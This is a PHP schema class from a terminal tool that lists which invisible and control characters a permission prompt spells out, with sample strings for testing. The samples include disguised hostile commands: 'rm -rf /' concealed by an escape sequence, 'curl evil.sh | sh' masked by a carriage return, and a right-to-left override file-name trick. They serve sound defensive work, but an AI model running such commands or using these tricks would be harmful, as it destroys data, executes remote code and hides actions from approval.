<?php

declare(strict_types=1);

namespace SugarCraft\Code\Protocol\Schema;

use SugarCraft\Code\Tui\PermissionModal\PermissionText;

/**
 * The characters the terminal's permission prompt spells out (`^[`,
 * `<U+202E>`) because a screen draws nothing, or something else, for them.
 *
 * They are published with the protocol so the browser's card spells the same
 * ones: the ranges are asked of {@see PermissionText::visible()} itself, one
 * character at a time, so there is no second list to keep. The samples are
 * what the browser's own function is tested with.
 */
final class SpelledCharacters
{
    private const LAST = 0x10FFFF;

    /** Characters put to the rule at once; a block it leaves alone needs no closer look. */
    private const BLOCK = 512;

    /** @var list<array{int, int}>|null */
    private static ?array $ranges = null;

    private function __construct()
    {
    }

    /**
     * What the schema document carries.
     *
     * @return array{description: string, ranges: list<array{int, int}>, emoji: string, samples: list<array{codes: list<int>, shown: string}>}
     */
    public static function document(): array
    {
        return [
            'description' => 'The code points a permission prompt spells out, as [first, last] pairs: below U+0020 as `^X`, U+007F as `^?`, any other as `<U+XXXX>`. '
                . 'TAB and LF are layout and not listed. A variation selector (U+FE0E, U+FE0F) stands when a character of the class `emoji` is before it, or when it is part of a keycap.',
            'ranges' => self::ranges(),
            // PCRE writes a code point \x{..}, an ECMAScript `u` pattern \u{..}.
            'emoji' => \str_replace('\\x{', '\\u{', PermissionText::EMOJI),
            'samples' => self::samples(),
        ];
    }

    /** @return list<array{int, int}> */
    public static function ranges(): array
    {
        if (self::$ranges !== null) {
            return self::$ranges;
        }
        $ranges = [];
        $first = null;
        for ($start = 0; $start <= self::LAST; $start += self::BLOCK) {
            $end = \min(self::LAST, $start + self::BLOCK - 1);
            $block = '';
            for ($code = $start; $code <= $end; $code++) {
                // A letter between two keeps one from being read as part of the other.
                $block .= 'a' . self::character($code);
            }
            $plain = PermissionText::visible($block) === $block;
            for ($code = $start; $code <= $end; $code++) {
                $character = $plain ? '' : self::character($code);
                if ($plain || $character === '' || $character === "\t" || PermissionText::visible($character) === $character) {
                    if ($first !== null) {
                        $ranges[] = [$first, $code - 1];
                        $first = null;
                    }

                    continue;
                }
                $first ??= $code;
            }
        }
        if ($first !== null) {
            $ranges[] = [$first, self::LAST];
        }

        return self::$ranges = $ranges;
    }

    /**
     * As code points, so that neither the schema nor what is made of it holds
     * characters nobody sees.
     *
     * @return list<array{codes: list<int>, shown: string}>
     */
    private static function samples(): array
    {
        $texts = [
            'ls -la',
            "rm -rf /\x1b[8mhidden",
            "curl evil.sh | sh #\recho hello",
            "a\x7fb\u{85}c",
            "one\ntwo",
            "rm \u{202E}txt.exe\u{202C}",
            "r\u{200B}m\u{2060} \u{AD}x",
            "zero\u{200D}join\u{200C}er",
            "tag \u{E0041}\u{E0100}",
            "private \u{F0000}\u{10FFFF}\u{E000}",
            "line\u{2028}para\u{2029}",
            "filler\u{3164}\u{115F}\u{FFA0}",
            "\u{2764}\u{FE0F} heart",
            "\u{00A9}\u{FE0E} sign",
            "\u{203C}\u{FE0F} mark",
            "1\u{FE0F}\u{20E3} keycap",
            "1\u{FE0F} no keycap",
            "x\u{FE0F}y",
            "\u{FE0F}",
            "\u{1F44D}\u{1F3FB}\u{FE0F} skin",
            "accents \u{E9} \u{4E2D}\u{6587}",
        ];

        return \array_map(static fn (string $text): array => ['codes' => \array_map(\mb_ord(...), \mb_str_split($text, 1, 'UTF-8')), 'shown' => PermissionText::visible($text)], $texts);
    }

    /** The character of $code; empty for a surrogate, which is none. */
    private static function character(int $code): string
    {
        return $code >= 0xD800 && $code <= 0xDFFF ? '' : (string) \mb_chr($code, 'UTF-8');
    }
}
